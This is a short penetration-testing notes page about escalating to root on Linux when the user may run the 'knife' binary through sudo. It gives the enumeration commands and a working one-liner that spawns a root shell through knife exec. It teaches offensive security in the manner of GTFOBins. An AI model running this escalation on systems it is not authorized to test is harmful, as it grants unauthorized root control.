---
title: "Sudo Knife Abuse | Linux Privilege Escalation"
description: >-
  Sudo (Knife) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo knife

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (Knife)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
By running `sudo -l`, the user can run the `knife` binary as root:

<div data-full-width="true"><figure><img src="../../.gitbook/assets/{0CD289DE-20E3-4A68-90F7-809556CDC11A}.png" alt=""><figcaption></figcaption></figure></div>

This binary is listed on GTFOBins as a privilege escalation vector.

{% embed url="https://gtfobins.github.io/gtfobins/knife/#sudo" %}

<figure><img src="../../.gitbook/assets/{C093739F-84FF-462F-9D70-48951E7337C1}.png" alt=""><figcaption></figcaption></figure>

**Exploitation**

Use the command above to get a root shell.

```bash
sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```

<figure><img src="../../.gitbook/assets/image (972).png" alt=""><figcaption></figcaption></figure>
